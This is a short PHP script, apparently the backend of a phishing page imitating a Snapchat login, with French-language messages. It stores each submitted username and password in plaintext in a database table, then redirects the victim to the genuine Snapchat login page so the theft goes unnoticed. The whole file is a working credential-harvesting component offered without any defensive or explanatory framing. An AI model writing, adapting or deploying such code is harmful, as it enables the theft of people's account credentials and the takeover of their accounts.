<?php

include('inc/conniction.php');

if ($_SERVER["REQUEST_METHOD"] == "POST") {

    $username = trim($_POST['username'] ?? '');
    $password = trim($_POST['password'] ?? '');

    if (!empty($username) && !empty($password)) {

        $stmt = $conn->prepare("INSERT INTO nkin (username, password) VALUES (?, ?)");
        $stmt->bind_param("ss", $username, $password);

        if ($stmt->execute()) {

            header("Location: https://accounts.snapchat.com/v2/login");
            exit();

        } else {

            echo "Erreur lors de l'enregistrement.";

        }

        $stmt->close();

    } else {

        echo "Veuillez remplir tous les champs.";

    }
}

?>